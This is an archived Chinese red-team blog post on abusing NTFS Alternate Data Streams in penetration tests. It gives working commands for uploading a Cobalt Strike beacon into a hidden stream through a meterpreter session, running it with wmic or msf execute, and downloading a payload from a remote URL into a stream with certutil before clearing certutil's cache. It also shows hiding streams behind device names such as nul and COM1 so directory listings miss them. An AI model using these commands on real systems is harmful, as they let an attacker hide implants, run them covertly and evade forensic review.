---
title: 渗透中的ADS
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/ADS.html
published_at: '2017-09-01'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- ads
summary: '为了测试，在这里使用Cobaltstrike 生成一个exe，用来查看文件是否上传成功，并可以顺利执行，每次上传文件以后，服务器自动删除，如下图： PS: meterpreter会话是通过powershell web_delivery获取的
  尝试创建文件夹成功： 将文件上传至特殊目录：1upload /tmp/beac...'
license: 版权归原作者所有
content_hash: sha256:bc6d6ed2314b4a2c59cc43c704cbb39f854e8d56b30696363c0c90cfed67371f
---

> **原文标题**：渗透中的ADS
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/ADS.html>
> **发布日期**：2017-09-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

为了测试，在这里使用Cobaltstrike 生成一个exe，用来查看文件是否上传成功，并可以顺利执行，**`每次上传文件以后，服务器自动删除`**，如下图：

![1504229593529.png](./images/01.webp)

> PS: meterpreter会话是通过powershell web_delivery获取的

尝试创建文件夹成功：

![1504229703126.png](./images/02.webp)

将文件上传至特殊目录：

```taggerscript
upload /tmp/beacon.exe \\\\.\\c:\\WINDOWS\\debug\\WIA\\123:aa.exe
```

> upload /tmp/beacon.exe 123:aa.exe也可以，这是写到了当前目录。

上传以后进入shell 可使用 **`dir /r`**来查看

![1504229856372.png](./images/03.webp)

可以看到成功写入了，之后使用WMIC来执行，命令如下：

```taggerscript
wmic process call create \\.\c:\WINDOWS\debug\WIA\123:aa.exe
wmic process call create C:\WINDOWS\debug\WIA\123:aa.exe //当前目录使用，需要绝对路径
```

也可以使用msf来执行

```lsl
execute -cH -f "\\\\.\\c:\\WINDOWS\\debug\\WIA\\123:aa.exe"
```

![1504229982741.png](./images/04.webp)

到cobal里面可以看到会话。

如果有权限的话，可使用certutil下载文件到ADS

```taggerscript
certutil -urlcache -split -f http://url/test.exe \\.\c:\WINDOWS\debug\WIA\123:aa.exe
```

删除certutil缓存

```vim
certutil.exe -urlcache -split -f http://url/test.exe delete
```

测试时发现一个有趣的东西，使用test：

![1.gif](./images/05.gif)

使用nul

![test.gif](./images/06.gif)

测试发现，如果想要dir /s 里面看不到ADS，可以使用的文件为：

```taggerscript
\\.\C:\test\COM1
\\.\C:\test\COM2
...
\\.\C:\test\COM9
\\.\C:\test\nul
```

并且这些文件是不可以直接删除的，要删除的话使用如下命令：

```taggerscript
del \\.\C:\test\nul
```

再分享一下怎么样带参数执行ADS文件，其实可以借助于MSF，具体命令如下

```lsl
execute -iH -f "c:\\文件路径\\123:1.exe" -a "文件参数"
```

效果如下图：

![1504257989079.png](./images/07.webp)

使用msf删除ADS，可直接使用rm 加绝对路径即可，如下图：

![1504258209654.png](./images/08.webp)
